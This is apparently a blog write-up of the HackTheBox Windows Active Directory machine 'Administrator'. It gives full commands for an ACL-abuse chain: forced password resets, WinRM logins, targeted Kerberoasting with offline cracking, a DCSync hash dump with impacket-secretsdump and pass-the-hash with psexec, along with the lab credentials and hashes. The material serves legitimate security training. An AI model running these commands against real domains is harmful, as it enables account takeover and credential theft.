---
title: HackTheBox | Administrator
description: Writeup of the medium-rated Windows Active Directory machine Administrator from HackTheBox.
date: 2024-11-10 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, BloodHound, ACL Abuse, GenericAll, ForceChangePassword, Password Safe, Targeted Kerberoasting, DCSync, Pass-the-Hash, netexec, impacket]
image:
  path: /assets/img/ad-administrator/administrator.webp
---

<div class="writeup medium" markdown="1">

> **Administrator** is a medium-rated Windows Active Directory machine on HackTheBox, given as an assumed breach with credentials for `Olivia`. It's a pure ACL-abuse chain: Olivia has `GenericAll` over Michael, Michael can force-change Benjamin's password, Benjamin can read a Password Safe backup over FTP that holds Emily's password, Emily can targeted-Kerberoast Ethan, and Ethan has DCSync rights. Dumping the domain and passing the Administrator hash finishes the box.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC.administrator.htb</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2022</span></div>
  <div><span class="k">Difficulty</span><span class="v">Medium</span></div>
  <div><span class="k">Given creds</span><span class="v">Olivia (assumed breach)</span></div>
  <div><span class="k">Key path</span><span class="v">ACL chain → Kerberoast → DCSync</span></div>
</div>

## Reconnaissance

### Port scan

```bash
$ nmap -p- -T4 10.10.11.42
$ nmap -p21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,... -sC -sV -oN nmap.txt 10.10.11.42
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb)
445/tcp  open  microsoft-ds
5985/tcp open  http          (WinRM)
Service Info: Host: DC; OS: Windows
```

A **domain controller** (`DC.administrator.htb`, Windows Server 2022) with FTP, DNS, Kerberos, LDAP, SMB and WinRM. The box is an assumed breach, so we start with `Olivia` / `ichliebedich`.

### SMB enumeration

With Olivia's credentials I enumerated shares (only defaults) and users:

```bash
$ netexec smb 10.10.11.42 -u Olivia -p ichliebedich --shares
$ netexec smb 10.10.11.42 -u Olivia -p ichliebedich --users
```

![SMB shares](/assets/img/ad-administrator/01-shares.webp)
_Only the default shares are present._

![Domain users](/assets/img/ad-administrator/02-users.webp)
_The domain users; olivia, michael and emily can log in over WinRM._

The password policy has no lockout threshold:

![Password policy](/assets/img/ad-administrator/03-pass-policy.webp)
_No account lockout threshold._

## ACL abuse

Loading BloodHound data as Olivia reveals a chain of ACL-based takeovers between users.

### Olivia → Michael

Olivia has **GenericAll** over `Michael`, so I reset his password and log in:

![Olivia has GenericAll over Michael](/assets/img/ad-administrator/04-olivia-genericall.webp)
_Olivia can fully control the Michael account._

```bash
$ net rpc password "michael" "newP@ssword2022" -U "ADMINISTRATOR/Olivia%ichliebedich" -S "dc.administrator.htb"
$ evil-winrm -i administrator.htb -u michael -p 'newP@ssword2022'
```

### Michael → Benjamin

Michael has **ForceChangePassword** over `Benjamin`, so I reset his password too:

![Michael can force-change Benjamin's password](/assets/img/ad-administrator/05-michael-forcechange.webp)
_Michael holds ForceChangePassword over Benjamin._

```bash
$ net rpc password "Benjamin" "newP@ssword2023" -U "ADMINISTRATOR/Michael%newP@ssword2022" -S "dc.administrator.htb"
```

## Credential access

### Benjamin → Emily (Password Safe)

Benjamin can read a backup over FTP that contains a **Password Safe** database (`.psafe3`). I cracked its master password (`pwsafe2john` + john) and opened it in [Password Safe](https://pwsafe.org/), which stored Emily's password:

![Password Safe backup](/assets/img/ad-administrator/06-emily-1.webp)
_A Password Safe database recovered via Benjamin's FTP access._

![Opening the database](/assets/img/ad-administrator/07-emily-2.webp)
_Cracking the master password opens the vault._

- **Username:** `emily`
- **Password:** `UXLCI5iETUsIBoFVTj8yQFKoHjXmb`

```bash
$ evil-winrm -i administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```

![Shell as Emily](/assets/img/ad-administrator/08-evilwinrm-emily.webp)
_WinRM shell as Emily._

### Emily → Ethan (targeted Kerberoasting)

Emily has write access over `Ethan`, which lets me set an SPN on his account, request a service ticket, and crack it offline (**targeted Kerberoasting**):

![Emily can target Ethan](/assets/img/ad-administrator/09-ethan-target.webp)
_Emily has the rights needed to Kerberoast Ethan._

```bash
$ python3 targetedKerberoast.py -d administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --users-file test-user.txt
```

![Targeted Kerberoast](/assets/img/ad-administrator/10-targeted-kerberoast.webp)
_Requesting Ethan's service ticket._

```bash
$ john ethan-tgs.txt --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt
```

![Cracking Ethan's ticket](/assets/img/ad-administrator/11-crack-ethan.webp)
_The ticket cracks to Ethan's password._

## Privilege Escalation: DCSync

`Ethan` holds `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` over the domain, i.e. **DCSync** rights:

![Ethan has DCSync rights](/assets/img/ad-administrator/12-ethan-dcsync.webp)
_Ethan can replicate directory changes._

So I dumped the domain hashes from NTDS:

```bash
$ impacket-secretsdump administrator.htb/ethan:'<ethan-pass>'@10.10.11.42
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
```

![Dumping NTDS](/assets/img/ad-administrator/13-ntds-dump.webp)
_DCSync dumps every account hash, including Administrator._

## Objective: Administrator

Passing the Administrator hash gives a shell on the DC:

```bash
$ impacket-psexec -hashes ':3dc553ce4b9fd20bd016e098d2d2fd2e' administrator.htb/administrator@administrator.htb
```

![Administrator shell via Pass-the-Hash](/assets/img/ad-administrator/14-psexec-admin.webp)
_Pass-the-Hash gives a shell as Administrator._

## Attack chain

From the given foothold to domain takeover:

1. Enumerated the domain as `Olivia` (assumed breach) and loaded BloodHound.
2. Used Olivia's `GenericAll` to reset `Michael`, then Michael's `ForceChangePassword` to reset `Benjamin`.
3. Read a Password Safe backup through Benjamin's FTP access and recovered `Emily`'s password.
4. Targeted-Kerberoasted `Ethan` with Emily's write access and cracked his ticket.
5. Abused Ethan's DCSync rights to dump the domain hashes.
6. Passed the Administrator hash for a shell on the DC.

![Administrator attack path from Olivia to domain takeover](/assets/img/ad-administrator/administrator-attack-chain.svg)
_The full path, from the Olivia foothold to Administrator._

## Key takeaways

What this box is really teaching:

- ACL misconfigurations chain. A series of `GenericAll` / `ForceChangePassword` edges walked one low-privileged user up to Domain Admin.
- Map the graph first. BloodHound turned a pile of accounts into a clear, ordered path.
- Password managers are only as safe as their backups. A readable Password Safe database handed over another user's credentials.
- Write access enables Kerberoasting. Being able to set an SPN on a target account (targeted Kerberoasting) turns a weak service password into a foothold.
- Replication rights are domain admin. Any account with `DS-Replication-Get-Changes(-All)` can DCSync every hash.

</div>
